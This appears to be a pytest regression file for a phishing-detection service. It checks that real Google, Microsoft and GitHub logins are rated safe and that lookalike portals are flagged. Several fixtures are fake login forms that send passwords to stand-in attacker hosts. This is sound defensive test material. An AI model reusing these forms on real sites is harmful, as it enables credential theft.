"""
SecureAI Shield — Critical Regression Tests for Cloud Login False Positives & Fake Phishing Portals
Verifies Section 68 requirements:
Test A: Legitimate Cloud Logins MUST NOT be blocked or classified as credential theft.
Test B: Fake Lookalike Cloud Logins MUST be intercepted and classified as threats.
"""

import pytest
from app.phishing.service import PhishingService
from app.gateway.service import gateway_service
from app.phishing.trust_engine import trust_engine, TrustLevel
from app.phishing.domain_identity import domain_identity_engine


@pytest.mark.asyncio
async def test_legitimate_google_login():
    """
    Test A1: Google Sign-in (accounts.google.com)
    Legitimate authentication page with password field must have low risk and be allowed.
    """
    url = "https://accounts.google.com/v3/signin/identifier"
    page_data = {
        "password_fields": 1,
        "form_count": 1,
        "external_form_actions": [],  # Same origin
    }

    # 1. Test Trust Engine evaluation
    trust_eval = trust_engine.evaluate_navigation(url, has_password_field=True)
    assert trust_eval.trust_level == TrustLevel.VERIFIED
    assert trust_eval.is_authenticated_provider is True
    assert trust_eval.expected_form_submission is True
    assert trust_eval.cross_origin_violation is False

    # 2. Test Phishing Service (Rules + ML)
    service = PhishingService()
    result = await service.analyze_url(url, page_data)
    assert result["risk_score"] <= 25.0
    assert result["is_phishing"] is False
    assert result["severity"] == "safe"
    # Verify no false credential harvesting signal
    signals = [s["signal"] for s in result["rule_signals"]]
    assert "credential_harvesting" not in signals
    assert "domain_impersonation" not in signals

    # 3. Test Pre-Navigation Gateway Inspection
    gateway_report = await gateway_service.inspect_url(
        url,
        html_content="""
        <html>
        <head><title>Sign in - Google Accounts</title></head>
        <body>
            <form action="https://accounts.google.com/signin/challenge" method="POST">
                <input type="email" name="identifier" />
                <input type="password" name="Passwd" />
                <button type="submit">Next</button>
            </form>
        </body>
        </html>
        """
    )
    assert gateway_report["decision"] == "SAFE"
    assert gateway_report["action"] in ["ALLOW", "ALLOW_WITH_MONITORING"]
    assert gateway_report["risk_score"] <= 25.0
    assert gateway_report["trust_level"] == "VERIFIED"


@pytest.mark.asyncio
async def test_legitimate_microsoft_login():
    """
    Test A2: Microsoft Online / Azure AD Login (login.microsoftonline.com)
    Must be recognized as legitimate authentication.
    """
    url = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=12345&redirect_uri=https%3A%2F%2Fapp.example.com"
    page_data = {
        "password_fields": 1,
        "form_count": 1,
        "external_form_actions": ["https://login.microsoftonline.com/kmsi"],
    }

    service = PhishingService()
    result = await service.analyze_url(url, page_data)
    assert result["risk_score"] <= 25.0
    assert result["is_phishing"] is False
    assert result["severity"] == "safe"

    gateway_report = await gateway_service.inspect_url(
        url,
        html_content="""
        <form action="https://login.microsoftonline.com/common/login" method="POST">
            <input type="text" name="loginfmt" />
            <input type="password" name="passwd" />
        </form>
        """
    )
    assert gateway_report["decision"] == "SAFE"
    assert gateway_report["risk_score"] <= 25.0


@pytest.mark.asyncio
async def test_legitimate_github_login():
    """
    Test A3: GitHub Login (github.com/login)
    Standard username and password form.
    """
    url = "https://github.com/login"
    page_data = {
        "password_fields": 1,
        "form_count": 1,
        "external_form_actions": [],
    }

    service = PhishingService()
    result = await service.analyze_url(url, page_data)
    assert result["risk_score"] <= 25.0
    assert result["is_phishing"] is False


@pytest.mark.asyncio
async def test_fake_google_phishing_portal():
    """
    Test B1: Fake Google Login Portal (accounts-google.security-update.xyz)
    Lookalike domain targeting Google credentials must be detected and blocked.
    """
    url = "https://accounts-google.security-update.xyz/signin/v2"
    page_data = {
        "password_fields": 1,
        "form_count": 1,
        "external_form_actions": ["https://bulletproof-c2.xyz/collect"],
    }

    # 1. Identity Engine must catch brand impersonation
    identity = domain_identity_engine.analyze_domain(url)
    assert identity.impersonated_brand == "google"
    assert identity.registered_domain == "security-update.xyz"

    # 2. Phishing Service evaluation
    service = PhishingService()
    result = await service.analyze_url(url, page_data)
    assert result["risk_score"] >= 60.0
    signals = [s["signal"] for s in result["rule_signals"]]
    assert "domain_impersonation" in signals
    assert "credential_harvesting" in signals

    # 3. Gateway inspection must block
    gateway_report = await gateway_service.inspect_url(
        url,
        html_content="""
        <form action="https://bulletproof-c2.xyz/collect" method="POST">
            <input type="text" name="email" />
            <input type="password" name="password" />
        </form>
        """
    )
    assert gateway_report["decision"] in ["SUSPICIOUS", "MALICIOUS"]
    assert gateway_report["risk_score"] >= 70.0


@pytest.mark.asyncio
async def test_fake_paypal_verification_portal():
    """
    Test B2: Spoofed PayPal Verification with C2 Exfiltration
    """
    url = "https://secure-paypal-verify.xyz/login"
    gateway_report = await gateway_service.inspect_url(url)
    assert gateway_report["decision"] == "MALICIOUS"
    assert gateway_report["risk_score"] >= 76.0
    assert gateway_report["action"] == "BLOCK"
    assert any("impersonation" in item["reason"].lower() or "credential" in item["reason"].lower()
               for item in gateway_report["risk_breakdown"])


@pytest.mark.asyncio
async def test_same_origin_vs_cross_origin_distinction():
    """
    Test: The mere presence of a password field does not make a site malicious.
    Case 1: Unknown ordinary site with same-origin password submission -> LOW/SAFE risk.
    Case 2: Unknown site with cross-origin password submission to third-party C2 -> HIGH risk.
    """
    # Case 1: Same origin blog/forum login
    url_same = "https://community-blog.org/member/login"
    rep_same = await gateway_service.inspect_url(
        url_same,
        html_content="<form action='https://community-blog.org/api/login' method='POST'><input type='password' name='p'></form>"
    )
    # Password field alone should NOT cause malicious classification
    assert rep_same["decision"] != "MALICIOUS"
    assert rep_same["risk_score"] < 40.0

    # Case 2: Cross origin password submission to arbitrary external server
    url_cross = "https://community-blog.org/member/login"
    rep_cross = await gateway_service.inspect_url(
        url_cross,
        html_content="<form action='https://unrelated-harvester.online/harvest' method='POST'><input type='password' name='p'></form>"
    )
    # Exfiltrating password to cross-origin server must elevate risk
    assert rep_cross["risk_score"] > rep_same["risk_score"]
    assert any("cross-origin" in item["reason"].lower() or "exfiltration" in item["reason"].lower()
               for item in rep_cross["risk_breakdown"])
